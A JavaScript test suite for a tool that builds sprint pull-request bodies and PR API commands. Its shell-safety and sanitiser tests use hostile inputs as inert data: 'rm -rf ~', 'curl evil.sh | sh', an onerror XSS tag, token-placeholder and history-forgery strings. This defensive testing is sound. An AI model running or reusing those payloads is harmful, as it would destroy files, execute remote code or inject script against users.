import { test, describe } from 'node:test';
import assert from 'node:assert/strict';

import {
    buildSprintPrBody as buildSprintPrBodyParts, buildSprintPrTitle, parseRunHistory, sanitizePrMarkdown,
    RUN_HISTORY_MAX_ENTRIES, RUN_HISTORY_MARKER, fitSectionsToBudget, NOTES_CONTINUED_MARKER, OVERFLOW_POINTER_RESERVE, MERGE_ASSESSMENT_CONTINUED_MARKER, ANALYSIS_POINTER_LINE,
} from '../fleet-sprint/pr-body.mjs';
import {
    buildCreatePrCommand as rawBuildCreatePrCommand, buildFindPrCommand, buildUpdatePrCommand as rawBuildUpdatePrCommand, PR_DESCRIPTION_MAX_LENGTH,
    getProviderTextLimits, capDescriptionPreservingHiddenTail,
} from '../fleet-sprint/vcs-module.mjs';
import { raiseVcsPrForMember } from '../fleet-sprint/vcs-auth.mjs';
import { runPublishPrPhase } from '../fleet-sprint/phases/publish-pr.mjs';
import { finalizeAbort } from '../fleet-sprint/runner.js';
import { SprintPlanRejectedError } from '../fleet-sprint/errors.mjs';
import { withPayloadPath, stagedJson, createStagedFileRecorder, TEST_MEMBER_FOLDER } from './helpers/vcs-payload-test.mjs';

// Request bodies are staged member-side (curl --data-binary @<path>); the
// wrappers supply the fixture payload_path for each call's os.
const buildCreatePrCommand = withPayloadPath(rawBuildCreatePrCommand);
const buildUpdatePrCommand = withPayloadPath(rawBuildUpdatePrCommand);
// buildSprintPrBody returns { body, overflow, notes }; most checks read the description.
const buildSprintPrBody = (opts) => buildSprintPrBodyParts(opts).body;

// =============================================================================
// Sprint PR body format + existing-PR rewrite on relaunch.
//
// (1) The reviewer's notes used to be squeezed through a single-line
//     shell-argument sanitizer, so paragraphs and bullet lists reached the
//     PR as one line. The body is now markdown built by pr-body.mjs and must
//     keep its line structure all the way through every provider's command
//     builder, on POSIX and PowerShell members alike.
// (2) A relaunch on a branch that already has a PR used to log "idempotent
//     success" and leave the old verdict in the title/body. It must now find
//     the PR, rewrite title + body for the new run and carry earlier runs
//     forward in the hidden run-history block.
//
// ASCII only.
// =============================================================================

const NOTES = [
    'All acceptance criteria met; two follow-ups noted.',
    '',
    'Verified:',
    '- task A: unit tests green (12/12)',
    '- task B: build passes on all three OSes',
    '',
    'Follow-ups:',
    '1. tighten the retry backoff',
    '2. document the new flag',
    '',
    'Closing paragraph with "quotes", an apostrophe\'s, $HOME and `code`.',
].join('\n');

const NOW = new Date('2026-10-01T09:30:00Z');

const EXPECTED_BODY = [
    '<!-- fleet-sprint:pr-block v1 -->',
    '## Sprint verdict: PASS',
    '',
    '- **Goal:** Ship the widget store',
    '- **Branch:** `feat/widgets` -> `main`',
    '- **Run:** `run-2` (2026-10-01T09:30Z)',
    ANALYSIS_POINTER_LINE,
    '',
    '### Reviewer notes',
    '',
    'All acceptance criteria met; two follow-ups noted.',
    '',
    'Verified:',
    '- task A: unit tests green (12/12)',
    '- task B: build passes on all three OSes',
    '',
    'Follow-ups:',
    '1. tighten the retry backoff',
    '2. document the new flag',
    '',
    'Closing paragraph with "quotes", an apostrophe\'s, $HOME and `code`.',
    '',
    '### Details',
    '',
    '- Regression pass: skipped by launch option -- not run this sprint.',
    '',
    '---',
    '',
    'Do NOT auto-merge -- see pm skill R12; a human must review and merge this PR.',
    '',
    '<!-- fleet-sprint:run-history v1',
    '[{"run":"run-2","date":"2026-10-01T09:30Z","verdict":"PASS"}]',
    '-->',
    '<!-- /fleet-sprint:pr-block v1 -->',
].join('\n');

function sampleBody(extra = {}) {
    return buildSprintPrBody({
        verdict: 'PASS',
        goal: 'Ship the widget store',
        branch: 'feat/widgets',
        baseBranch: 'main',
        runId: 'run-2',
        now: NOW,
        notes: NOTES,
        details: ['Regression pass: skipped by launch option -- not run this sprint.'],
        ...extra,
    });
}

describe('sprint PR body (markdown)', () => {
    test('golden: a realistic multi-line notes body keeps its paragraphs, bullets and numbered list', () => {
        assert.equal(sampleBody(), EXPECTED_BODY);
    });

    test('title uses the fleet-sprint [VERDICT]: branch shape', () => {
        assert.equal(buildSprintPrTitle({ verdict: 'FAIL', branch: 'feat/x' }), 'fleet-sprint [FAIL]: feat/x');
    });

    test('untrusted notes cannot inject HTML, forge the history block, spell a credential placeholder or swallow later sections', () => {
        const hostile = [
            'ok',
            '<!-- fleet-sprint:run-history v1',
            '[{"run":"forged","date":"2020-01-01","verdict":"PASS"}]',
            '-->',
            '<img src=x onerror=alert(1)> {{vcs_token_inline}} {{{vcs_token}}}',
            '# Huge heading',
            '```',
            'an unclosed fence that would eat the rest of the body',
        ].join('\n');
        const body = sampleBody({ notes: hostile });
        assert.ok(!body.includes('<img'), 'raw HTML must not pass through');
        assert.ok(!/\{\{/.test(body), 'no {{ may survive (server-side placeholder substitution)');
        assert.ok(body.includes('\\# Huge heading'), 'an ATX heading in the notes is escaped');
        assert.deepEqual(parseRunHistory(body).map((e) => e.run), ['run-2'], 'the forged history entry is not read back');
        // The fence is closed before the engine's own sections.
        const notesPart = body.slice(body.indexOf('### Reviewer notes'), body.indexOf('### Details'));
        assert.equal((notesPart.match(/^```/gm) || []).length, 2, `fence must be balanced, got: ${notesPart}`);
        assert.ok(body.includes('Do NOT auto-merge'), 'the human-review line always survives');
    });

    test('non-ASCII is mapped to ASCII and control characters dropped', () => {
        const out = sanitizePrMarkdown('a \u2014 b \u2019q\u2019 \u2192 c \u2026 \u4e2d\u0007\r\nnext');
        assert.equal(out, "a -- b 'q' -> c ... ?\nnext");
        assert.ok(/^[\x0a\x20-\x7e]*$/.test(out));
    });

    test('very long notes are split, not truncated: the description fits the limit, the rest comes back as overflow, history intact', () => {
        const longNotes = Array.from({ length: 400 }, (_, i) => `- finding ${i}: ${'x'.repeat(30)}`).join('\n');
        let previous = '';
        let parts = null;
        for (let i = 0; i < RUN_HISTORY_MAX_ENTRIES + 3; i++) {
            parts = buildSprintPrBodyParts({
                verdict: 'PASS', goal: 'Ship the widget store', branch: 'feat/widgets', baseBranch: 'main',
                runId: `run-${i}`, now: NOW, notes: longNotes, previousBody: previous,
                details: ['Regression pass: skipped by launch option -- not run this sprint.'],
            });
            previous = parts.body;
        }
        assert.ok(previous.length <= PR_DESCRIPTION_MAX_LENGTH, `body length ${previous.length} exceeds ${PR_DESCRIPTION_MAX_LENGTH}`);
        assert.ok(previous.includes(NOTES_CONTINUED_MARKER), 'a split is marked in the notes section');
        assert.doesNotMatch(previous, /reviewer notes truncated/, 'no truncation marker: nothing is dropped');
        assert.equal(parts.notes, longNotes);
        assert.ok(parts.overflow.length > 0, 'the part that does not fit is returned');
        const inBody = parts.notes.slice(0, parts.notes.length - parts.overflow.length);
        assert.ok(previous.includes(`### Reviewer notes\n\n${inBody}\n\n${NOTES_CONTINUED_MARKER}`), 'the description carries exactly the notes prefix');
        assert.equal(inBody + parts.overflow, longNotes, 'description notes + overflow concatenate to the full notes');
        assert.equal(parseRunHistory(previous).length, RUN_HISTORY_MAX_ENTRIES, 'history is capped');
        assert.ok(previous.endsWith('-->'), 'the history block is never cut off by the provider-level cap');
    });

    test('maxLength is the provider limit: the same notes fit whole in a large description with no overflow', () => {
        const longNotes = Array.from({ length: 400 }, (_, i) => `- finding ${i}: ${'x'.repeat(30)}`).join('\n');
        const parts = buildSprintPrBodyParts({ verdict: 'PASS', branch: 'feat/widgets', runId: 'r', now: NOW, notes: longNotes, maxLength: 60000 });
        assert.equal(parts.overflow, '');
        assert.ok(parts.body.includes(longNotes));
        assert.ok(!parts.body.includes(NOTES_CONTINUED_MARKER));
        assert.ok(parts.body.length <= 60000);
    });

    test('order: the description starts with the verdict, then the merge assessment, then the notes', () => {
        const parts = buildSprintPrBodyParts({
            verdict: 'FAIL', branch: 'feat/widgets', runId: 'r', now: NOW, notes: 'n '.repeat(4000),
            mergeAssessment: { recommendation: 'do_not_merge', reason: 'r', value: 'v', risk: 'k', default_path_changes: 'd', proof: 'p' },
            maxLength: 3500,
        });
        const b = parts.body;
        assert.ok(b.startsWith('<!-- fleet-sprint:pr-block v1 -->\n## Sprint verdict: FAIL'), b.slice(0, 80));
        const iv = b.indexOf('## Sprint verdict');
        const ia = b.indexOf('### Merge assessment');
        const in_ = b.indexOf('### Reviewer notes');
        assert.ok(iv < ia && ia < in_, `verdict ${iv} < assessment ${ia} < notes ${in_}`);
        assert.ok(b.length <= 3500);
        assert.ok(parts.overflow.length > 0);
    });

    test('the engine cost block renders as a fenced Cost section after Details, before the human-review line', () => {
        const cost = 'Budget ceiling: not set.\nTracked spend (priced dispatches only): $1.2500.';
        const body = sampleBody({ costAnalysis: cost });
        assert.ok(body.includes(`### Cost\n\n\`\`\`\n${cost}\n\`\`\`\n`), body);
        assert.ok(body.indexOf('### Details') < body.indexOf('### Cost'));
        assert.ok(body.indexOf('### Cost') < body.indexOf('Do NOT auto-merge'));
    });

    test('the cost block is sanitized and its fence cannot be closed from inside', () => {
        const body = sampleBody({ costAnalysis: 'spend {{vcs_token}}\n```\n<b>x</b>' });
        assert.ok(!/\{\{/.test(body) && !body.includes('<b>'), body);
        assert.ok(body.includes('### Cost\n\n````\n'), 'fence is longer than any backtick run inside');
    });

    test('no cost block (the abort path) renders no Cost section -- body is unchanged', () => {
        assert.ok(!sampleBody().includes('### Cost'));
        assert.equal(sampleBody({ costAnalysis: '' }), EXPECTED_BODY);
    });
});

describe('run history marker round-trip', () => {
    test('an old body WITH the marker carries its runs forward, newest first', () => {
        const run1 = sampleBody({ verdict: 'ABORTED', runId: 'run-1', now: new Date('2026-09-22T08:00:00Z') });
        const run2 = sampleBody({ verdict: 'FAIL', runId: 'run-2', now: new Date('2026-09-23T08:00:00Z'), previousBody: run1 });
        const run3 = sampleBody({ verdict: 'PASS', runId: 'run-3', now: NOW, previousBody: run2 });
        assert.deepEqual(parseRunHistory(run3), [
            { run: 'run-3', date: '2026-10-01T09:30Z', verdict: 'PASS' },
            { run: 'run-2', date: '2026-09-23T08:00Z', verdict: 'FAIL' },
            { run: 'run-1', date: '2026-09-22T08:00Z', verdict: 'ABORTED' },
        ]);
        assert.ok(run3.includes('### Previous runs\n\n- `run-2` (2026-09-23T08:00Z): FAIL\n- `run-1` (2026-09-22T08:00Z): ABORTED'));
        assert.ok(run3.startsWith('<!-- fleet-sprint:pr-block v1 -->\n## Sprint verdict: PASS'));
    });

    test('an old body WITHOUT the marker (pre-format PR) is rewritten cleanly with a fresh history', () => {
        const legacy = 'Automated sprint (goal: x).\n\nFinal Verdict: FAIL\nNotes: one long line';
        const body = sampleBody({ previousBody: legacy });
        assert.equal(body, EXPECTED_BODY);
        assert.ok(!body.includes('Previous runs'));
    });

    test('a CRLF body (saved from a web editor) still carries its history forward', () => {
        const run1 = sampleBody({ verdict: 'FAIL', runId: 'run-1', now: new Date('2026-09-30T08:00:00Z') });
        const crlf = run1.replace(/\n/g, '\r\n');
        assert.ok(crlf.includes('v1\r\n['), 'sanity: the marker lines really are CRLF');
        assert.deepEqual(parseRunHistory(crlf), [{ run: 'run-1', date: '2026-09-30T08:00Z', verdict: 'FAIL' }]);
        const run2 = sampleBody({ runId: 'run-2', previousBody: crlf });
        assert.deepEqual(parseRunHistory(run2).map((e) => e.run), ['run-2', 'run-1']);
    });

    test('a malformed or tampered marker is ignored, never thrown on', () => {
        assert.deepEqual(parseRunHistory('<!-- fleet-sprint:run-history v1\nnot json\n-->'), []);
        assert.deepEqual(parseRunHistory('<!-- fleet-sprint:run-history v1\n{"a":1}\n-->'), []);
        assert.deepEqual(
            parseRunHistory('<!-- fleet-sprint:run-history v1\n[{"run":"ok","date":"2026-01-01","verdict":"MAYBE"},{"run":"r","date":"2026-01-02","verdict":"FAIL"}]\n-->'),
            [{ run: 'r', date: '2026-01-02', verdict: 'FAIL' }],
        );
    });
});

// -----------------------------------------------------------------------------
// Newlines survive the provider command builders end to end.
// -----------------------------------------------------------------------------
// The staged JSON body, after asserting nothing of it rides the command line.
function stagedBody(built) {
    return stagedJson(built);
}

const PROVIDERS = [
    { provider: 'github', coords: { repo: 'acme/widgets' }, bodyField: 'body' },
    { provider: 'azure-devops', coords: { repoRef: { org: 'acme', project: 'proj one', repo: 'widgets' } }, bodyField: 'description' },
];
const TARGETS = [
    { label: 'linux', os: 'linux', shell: '', decode: stagedBody },
    { label: 'windows+gitbash', os: 'windows', shell: 'gitbash', decode: stagedBody },
    { label: 'windows+powershell5', os: 'windows', shell: 'powershell5', decode: stagedBody },
    { label: 'windows+pwsh7', os: 'windows', shell: 'pwsh7', decode: stagedBody },
];

describe('the multi-line body reaches the provider byte-for-byte (create + update, every shell)', () => {
    const body = sampleBody();
    for (const p of PROVIDERS) {
        for (const t of TARGETS) {
            test(`${p.provider} create-pull-request (${t.label})`, () => {
                const built = buildCreatePrCommand({ provider: p.provider, ...p.coords, base: 'main', head: 'feat/widgets', title: 'T', body, token: 'tok', os: t.os, shell: t.shell });
                const payload = t.decode(built);
                assert.equal(payload[p.bodyField], body);
                assert.ok(payload[p.bodyField].includes('\n- task A: unit tests green (12/12)\n- task B'));
            });
            test(`${p.provider} update-pull-request (${t.label})`, () => {
                const built = buildUpdatePrCommand({ provider: p.provider, ...p.coords, pull_request_id: 7, title: 'fleet-sprint [PASS]: feat/widgets', body, token: 'tok', os: t.os, shell: t.shell });
                const payload = t.decode(built);
                assert.deepEqual(payload, { title: 'fleet-sprint [PASS]: feat/widgets', [p.bodyField]: body });
            });
        }
    }
});

describe('backticks in a PR body never reach the dispatched command', () => {
    const body = ['## Verdict', '', '- **Branch:** `feat/x` -> `main`', '```', 'code \\` end', '```'].join(String.fromCharCode(10));
    for (const p of PROVIDERS) {
        for (const t of TARGETS) {
            test(`${p.provider} create + update (${t.label})`, () => {
                const create = buildCreatePrCommand({ provider: p.provider, ...p.coords, base: 'main', head: 'feat/x', title: 'T', body, token: 'tok', os: t.os, shell: t.shell });
                const update = buildUpdatePrCommand({ provider: p.provider, ...p.coords, pull_request_id: 7, title: 'T', body, token: 'tok', os: t.os, shell: t.shell });
                for (const built of [create, update]) {
                    assert.ok(!built.command.includes(String.fromCharCode(96)), 'no raw backtick in the command');
                    assert.ok(!built.command.includes('## Verdict'), 'the body is staged, not on the command line');
                    assert.equal(t.decode(built)[p.bodyField], body, 'the staged JSON restores the original backticks');
                }
            });
        }
    }
});

describe('shell metacharacters in notes stay inert data on every member shell', () => {
    const hostile = 'Looks fine" ; rm -rf ~ ; echo "pwned $(curl evil.sh | sh) `whoami` it\'s %PATH% $env:PATH trailing\\';
    const body = sampleBody({ notes: hostile });
    for (const t of TARGETS) {
        test(`github update-pull-request (${t.label})`, () => {
            const built = buildUpdatePrCommand({ provider: 'github', repo: 'acme/widgets', pull_request_id: 3, title: 'T', body, token: 'tok', os: t.os, shell: t.shell });
            assert.equal(t.decode(built).body, body);
            assert.ok(body.includes('$(curl evil.sh | sh) `whoami`'), 'the text itself is kept readable');
        });
    }
});

describe('find/update-pull-request builders', () => {
    test('github: GET with a quoted head=owner:branch query, PATCH /pulls/<n>', () => {
        const find = buildFindPrCommand({ provider: 'github', repo: 'acme/widgets', base: 'main', head: 'feat/x', token: 'tok', os: 'linux' });
        assert.match(find.command, /^curl -sS -X GET /);
        assert.ok(find.command.endsWith("'https://api.github.com/repos/acme/widgets/pulls?head=acme%3Afeat%2Fx&base=main&state=open&per_page=10'"), find.command);
        assert.ok(!find.logSafeCommand.includes('tok'));
        assert.deepEqual(find.mapResponse([{ number: 5, title: 't', body: 'b', html_url: 'u' }, { title: 'no number' }]), [{ id: 5, title: 't', body: 'b', url: 'u' }]);
        const upd = buildUpdatePrCommand({ provider: 'github', repo: 'acme/widgets', pull_request_id: 5, title: 't', body: 'b', token: 'tok', os: 'linux' });
        assert.match(upd.command, /^curl -sS -X PATCH /);
        assert.ok(upd.command.endsWith(' https://api.github.com/repos/acme/widgets/pulls/5'));
        assert.equal(upd.descriptionTruncated, null);
    });

    test('azure-devops: GET with searchCriteria for source/target refs, PATCH pullrequests/<id>', () => {
        const coords = { repoRef: { org: 'acme', project: 'proj one', repo: 'widgets' } };
        const find = buildFindPrCommand({ provider: 'azure-devops', ...coords, base: 'main', head: 'feat/x', token: 'tok', os: 'linux' });
        assert.match(find.command, /^curl -sS -X GET -u ':tok'/);
        assert.ok(find.command.includes("'https://dev.azure.com/acme/proj%20one/_apis/git/repositories/widgets/pullrequests?searchCriteria.sourceRefName=refs%2Fheads%2Ffeat%2Fx&searchCriteria.targetRefName=refs%2Fheads%2Fmain&searchCriteria.status=active&api-version=7.1'"), find.command);
        assert.deepEqual(find.mapResponse({ value: [{ pullRequestId: 9, title: 't', description: 'd' }] }), [
            { id: 9, title: 't', body: 'd', url: 'https://dev.azure.com/acme/proj%20one/_git/widgets/pullrequest/9' },
        ]);
        const upd = buildUpdatePrCommand({ provider: 'azure-devops', ...coords, pull_request_id: 9, title: 't', body: 'x'.repeat(PR_DESCRIPTION_MAX_LENGTH + 5), token: 'tok', os: 'linux' });
        assert.match(upd.command, /^curl -sS -X PATCH /);
        assert.ok(upd.command.endsWith(' https://dev.azure.com/acme/proj%20one/_apis/git/repositories/widgets/pullrequests/9?api-version=7.1'));
        assert.deepEqual(upd.descriptionTruncated, { originalLength: PR_DESCRIPTION_MAX_LENGTH + 5, maxLength: PR_DESCRIPTION_MAX_LENGTH });
    });

    test('the backstop cap never cuts the run-history marker block, even with a long tail before it (every provider)', () => {
        const block = `<!-- ${RUN_HISTORY_MARKER}\n${JSON.stringify([{ run: 'run-9', date: '2026-10-01T09:30Z', verdict: 'PASS' }])}\n-->`;
        const coordsFor = {
            github: { repo: 'acme/widgets' },
            'azure-devops': { repoRef: { org: 'acme', project: 'proj one', repo: 'widgets' } },
            bitbucket: { repoRef: { workspace: 'acme', repo: 'widgets' } },
        };
        for (const provider of Object.keys(coordsFor)) {
            const max = getProviderTextLimits(provider).descriptionMaxLength;
            const longBody = `## Sprint verdict: PASS\n\n${'tail line of set-aside/details/cost\n'.repeat(Math.ceil(max / 30) + 50)}\n${block}`;
            assert.ok(longBody.length > max);
            const upd = buildUpdatePrCommand({ provider, ...coordsFor[provider], pull_request_id: 9, title: 't', body: longBody, token: 'tok', os: 'linux' });
            const sent = stagedJson(upd);
            const desc = provider === 'azure-devops' ? sent.description : (provider === 'bitbucket' ? sent.description : sent.body);
            assert.equal(desc.length, max, `${provider}: cut to its own limit`);
            assert.ok(desc.endsWith(`\n${block}`), `${provider}: the marker block is intact`);
            assert.deepEqual(parseRunHistory(desc).map((e) => e.run), ['run-9']);
            assert.deepEqual(upd.descriptionTruncated, { originalLength: longBody.length, maxLength: max });
        }
        assert.equal(capDescriptionPreservingHiddenTail('abc', 10), 'abc');
        assert.equal(capDescriptionPreservingHiddenTail('x'.repeat(20), 10), 'x'.repeat(10));
        assert.throws(() => capDescriptionPreservingHiddenTail(`x\n${block}`, 20), /trailing hidden block .* refusing to cut it/);
    });

    test('a non-numeric PR id is a typed ERROR, and a provider without the builders fails closed', () => {
        assert.throws(() => buildUpdatePrCommand({ provider: 'github', repo: 'a/b', pull_request_id: '5; rm', title: 't', body: 'b', token: 'tok' }), /^Error: ERROR: VCSModule: a numeric "pull_request_id"/);
        // Every PR-capable provider now ships find/update builders; a call
        // missing its required coordinates still fails closed with a typed ERROR.
        assert.throws(() => buildFindPrCommand({ provider: 'bitbucket', repo: 'a/b', base: 'main', head: 'x', token: 'tok' }), /^Error: ERROR: VCSModule: bitbucket "find-pull-request" needs workspace and repo/);
    });
});


// -----------------------------------------------------------------------------
// Merge assessment section + the shared PR-body section budget.
// -----------------------------------------------------------------------------
const ASSESSMENT = Object.freeze({
    value: 'Operators see the merge recommendation first.',
    risk: 'Low: additive optional field.',
    default_path_changes: 'none',
    blast_radius: 'Final Review output and the sprint PR body.',
    upgrade_impact: 'none',
    proof: 'Unit tests for schema, prompt and PR body.',
    recommendation: 'merge_after_proof',
    reason: 'No live PR raised on every hosting provider yet.',
});

/** The exact run-history marker block a body built at NOW for `run` ends with. */
function markerBlock(run, verdict = 'PASS') {
    // The run-history block, then the fleet block's closing marker.
    return `<!-- ${RUN_HISTORY_MARKER}\n${JSON.stringify([{ run, date: '2026-10-01T09:30Z', verdict }])}\n-->\n<!-- /fleet-sprint:pr-block v1 -->`;
}

describe('sprint PR body: Merge assessment section', () => {
    test('present -> a Merge assessment section near the top, above the notes, with every field and the recommendation', () => {
        const body = sampleBody({ mergeAssessment: ASSESSMENT });
        const expectedSection = [
            '### Merge assessment',
            '',
            '- **Recommendation:** `merge_after_proof` -- No live PR raised on every hosting provider yet.',
            '- **Value:** Operators see the merge recommendation first.',
            '- **Risk:** Low: additive optional field.',
            '- **Default-path changes:** none',
            '- **Blast radius:** Final Review output and the sprint PR body.',
            '- **Upgrade impact:** none',
            '- **Proof:** Unit tests for schema, prompt and PR body.',
            '',
            '### Reviewer notes',
        ].join('\n');
        assert.ok(body.includes('- **Run:** `run-2` (2026-10-01T09:30Z)\n' + ANALYSIS_POINTER_LINE + '\n\n' + expectedSection), body);
        assert.ok(body.indexOf('### Merge assessment') < body.indexOf('### Reviewer notes'));
        // Everything outside the new section is exactly the no-assessment body.
        assert.equal(body.replace(expectedSection, '### Reviewer notes'), EXPECTED_BODY);
    });

    test('absent (undefined, null or not an object) -> no section and the body is byte-identical to the pre-assessment output', () => {
        for (const mergeAssessment of [undefined, null, 'merge', 42, []]) {
            const body = sampleBody({ mergeAssessment });
            assert.equal(body, EXPECTED_BODY, `mergeAssessment=${JSON.stringify(mergeAssessment)}`);
            assert.ok(!body.includes('Merge assessment'));
        }
    });

    test('assessment text is sanitized: no raw HTML, no credential placeholder, no heading, one line per field', () => {
        const body = sampleBody({ mergeAssessment: { ...ASSESSMENT, risk: '<b>x</b> {{vcs_token}}\n# boom\nsecond line', recommendation: 'yolo' } });
        const section = body.slice(body.indexOf('### Merge assessment'), body.indexOf('### Reviewer notes'));
        assert.ok(!section.includes('<b>') && !/\{\{/.test(section), section);
        assert.ok(!/^#/m.test(section.replace('### Merge assessment', '')), section);
        assert.ok(section.includes('- **Risk:** &lt;b>x&lt;/b> { {vcs_token} } \\# boom second line'), section);
        assert.ok(section.includes('- **Recommendation:** (not given) --'), 'an unknown recommendation is never rendered as if valid');
    });

    test('an oversized assessment keeps its first lines and goes whole to the overflow comments; body <= PR_DESCRIPTION_MAX_LENGTH and the run-history marker block is intact', () => {
        const huge = Object.fromEntries(Object.keys(ASSESSMENT).map((k) => [k, `${k} `.repeat(3000)]));
        huge.recommendation = 'do_not_merge';
        const longNotes = Array.from({ length: 400 }, (_, i) => `- finding ${i}: ${'x'.repeat(30)}`).join('\n');
        const parts = buildSprintPrBodyParts({
            verdict: 'PASS', goal: 'Ship the widget store', branch: 'feat/widgets', baseBranch: 'main', runId: 'run-2', now: NOW,
            details: ['Regression pass: skipped by launch option -- not run this sprint.'],
            mergeAssessment: huge, notes: longNotes, costAnalysis: 'c'.repeat(2000),
        });
        const body = parts.body;
        assert.ok(body.length <= PR_DESCRIPTION_MAX_LENGTH, `body length ${body.length} exceeds ${PR_DESCRIPTION_MAX_LENGTH}`);
        assert.ok(body.endsWith('\n' + markerBlock('run-2')), `the marker block must close the body verbatim:\n${body.slice(-300)}`);
        const section = body.slice(body.indexOf('### Merge assessment'), body.indexOf('### Reviewer notes'));
        assert.ok(section.includes('- **Recommendation:** `do_not_merge`'), 'the recommendation line stays in the description');
        assert.ok(section.includes(MERGE_ASSESSMENT_CONTINUED_MARKER), 'the cut section says the full assessment is in the comments');
        assert.ok(section.length < 1600, `section length ${section.length}`);
        assert.ok(!/truncated to fit/.test(body), 'nothing in the description is truncated to fit');
        assert.ok(parts.overflowSections.some((x) => x.id === 'merge-assessment'));
        assert.ok(parts.overflowText.includes('- **Recommendation:** `do_not_merge`'), 'the recommendation line is in the comments');
        assert.ok(parts.overflowText.includes(`- **Risk:** ${'risk '.repeat(3000).trim()}`), 'every field is in the comments in full');
        assert.ok(parts.comments.length >= 1);
        assert.ok(body.includes('Do NOT auto-merge'), 'the human-review line always survives');
    });

    test('two extra registered sections plus an oversized assessment: body <= 3500 and ends with the run-history marker', () => {
        const huge = Object.fromEntries(Object.keys(ASSESSMENT).map((k) => [k, 'y'.repeat(5000)]));
        huge.recommendation = 'merge';
        const body = sampleBody({
            maxLength: 3500,
            notes: 'z'.repeat(6000),
            mergeAssessment: huge,
            sections: [
                { id: 'kb-report', priority: 60, heading: 'Knowledge bank report', text: Array.from({ length: 200 }, (_, i) => `- entry ${i}`).join('\n') },
                { id: 'kb-demotions', priority: 40, heading: 'Knowledge bank demotions', text: 'd'.repeat(4000) },
            ],
        });
        assert.ok(body.length <= 3500, `body length ${body.length} exceeds 3500`);
        assert.ok(body.endsWith('\n' + markerBlock('run-2')), body.slice(-300));
        assert.ok(body.includes('### Merge assessment') && body.includes('### Reviewer notes'));
    });

    test('extra sections render after the notes when they fit, and the lower priority one moves to the overflow comments first', () => {
        const fit = sampleBody({ sections: [{ id: 'a', priority: 60, heading: 'Extra A', text: 'alpha' }] });
        assert.ok(fit.includes('Follow-ups') && fit.indexOf('### Extra A\n\nalpha') > fit.indexOf('### Reviewer notes'));
        assert.ok(fit.indexOf('### Extra A') < fit.indexOf('### Details'));
        // Room for the high priority section (text + heading) plus the
        // overflow pointer line, but not both sections.
        const limit = EXPECTED_BODY.length + 450 + OVERFLOW_POINTER_RESERVE;
        const parts = buildSprintPrBodyParts({
            verdict: 'PASS', goal: 'Ship the widget store', branch: 'feat/widgets', baseBranch: 'main', runId: 'run-2', now: NOW, notes: NOTES,
            details: ['Regression pass: skipped by launch option -- not run this sprint.'],
            maxLength: limit,
            sections: [
                { id: 'hi', priority: 70, heading: 'High', text: 'h'.repeat(400) },
                { id: 'lo', priority: 20, heading: 'Low', text: 'l'.repeat(400) },
            ],
        });
        const tight = parts.body;
        assert.ok(tight.length <= limit, `length ${tight.length}`);
        assert.ok(tight.includes('h'.repeat(400)), 'the higher priority section keeps its full text');
        assert.ok(!tight.includes('l'.repeat(400)), 'the lower priority section is the one that does not fit');
        assert.ok(!/truncated to fit/.test(tight), 'no section is truncated to fit');
        assert.deepEqual(parts.overflowSections.map((x) => x.heading), ['Low']);
        assert.ok(parts.overflowText.includes(`### Low\n\n${'l'.repeat(400)}`), 'the whole section goes to the overflow comments');
    });
});

describe('fitSectionsToBudget', () => {
    const render = (t) => ['HEAD', t.a && `A:${t.a}`, t.b && `B:${t.b}`, 'MARKER'].filter(Boolean).join('\n');

    test('everything fits -> texts unchanged', () => {
        const out = fitSectionsToBudget({ maxLength: 100, render, sections: [{ id: 'a', priority: 2, text: 'aa' }, { id: 'b', priority: 1, text: 'bb' }] });
        assert.equal(out.body, 'HEAD\nA:aa\nB:bb\nMARKER');
        assert.deepEqual(out.clipped, []);
    });

    test('over budget -> the higher priority section keeps its text, total <= maxLength, the frame is untouched', () => {
        const out = fitSectionsToBudget({ maxLength: 200, render, sections: [{ id: 'a', priority: 1, text: 'a'.repeat(300) }, { id: 'b', priority: 9, text: 'b'.repeat(100) }] });
        assert.ok(out.body.length <= 200, `length ${out.body.length}`);
        assert.equal(out.texts.b, 'b'.repeat(100));
        assert.ok(out.body.startsWith('HEAD\n') && out.body.endsWith('\nMARKER'));
        assert.deepEqual(out.clipped, ['a']);
    });

    test('a section too small to carry anything is dropped, never left as a stub', () => {
        const out = fitSectionsToBudget({ maxLength: 120, render, sections: [{ id: 'a', priority: 1, text: 'a'.repeat(300) }, { id: 'b', priority: 9, text: 'b'.repeat(100) }] });
        assert.ok(out.body.length <= 120);
        assert.equal(out.texts.a, '');
        assert.ok(!out.body.includes('A:'));
    });

    test('duplicate section ids are refused', () => {
        assert.throws(() => fitSectionsToBudget({ maxLength: 10, render, sections: [{ id: 'a', priority: 1, text: '' }, { id: 'a', priority: 2, text: '' }] }), /duplicate section id/);
    });
});

describe('Publish PR: the final verdict merge assessment reaches the PR body', () => {
    test('a final verdict carrying merge_assessment renders the section with every field and the recommendation', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'PASS', notes: 'All good.', runId: 'run-ma', member: 'pub-ma', mergeAssessment: ASSESSMENT });
        const body = gh.pr.body;
        assert.ok(body.includes('### Merge assessment'), body);
        assert.ok(body.includes('- **Recommendation:** `merge_after_proof` -- No live PR raised on every hosting provider yet.'), body);
        for (const line of ['**Value:**', '**Risk:**', '**Default-path changes:**', '**Blast radius:**', '**Upgrade impact:**', '**Proof:**']) {
            assert.ok(body.includes(line), `missing ${line}`);
        }
        assert.ok(body.indexOf('### Merge assessment') < body.indexOf('### Reviewer notes'));
    });

    test('a final verdict without merge_assessment raises a body with no section, byte-identical to buildSprintPrBody without it', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'PASS', notes: 'All good.', runId: 'run-nma', member: 'pub-nma' });
        assert.ok(!gh.pr.body.includes('Merge assessment'));
        const stamp = /\(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}Z\)/.exec(gh.pr.body)[0].slice(1, -1);
        const expected = buildSprintPrBody({
            verdict: 'PASS', goal: 'Ship X', branch: 'feat/x', baseBranch: 'main', runId: 'run-nma',
            now: new Date(`${stamp.slice(0, -1)}:00Z`), notes: 'All good.', details: [null, null],
            setAside: [], waited: [], costAnalysis: undefined,
        });
        assert.equal(gh.pr.body, expected);
    });
});

// -----------------------------------------------------------------------------
// Existing-PR path: a fake GitHub behind vcs_credential_exec.
// -----------------------------------------------------------------------------
function fakeGitHub({ existing = null, failUpdateOnce = 0 } = {}) {
    const staged = createStagedFileRecorder();
    const state = { pr: existing ? { number: 42, ...existing } : null, calls: [], failUpdate: failUpdateOnce, staged };
    const respond = (status, body) => ({ content: [{ text: '' }], structuredContent: { ok: true, reason: 'ok', exitCode: 0, stdout: `${JSON.stringify(body)}\n${status}`, stderr: '' } });
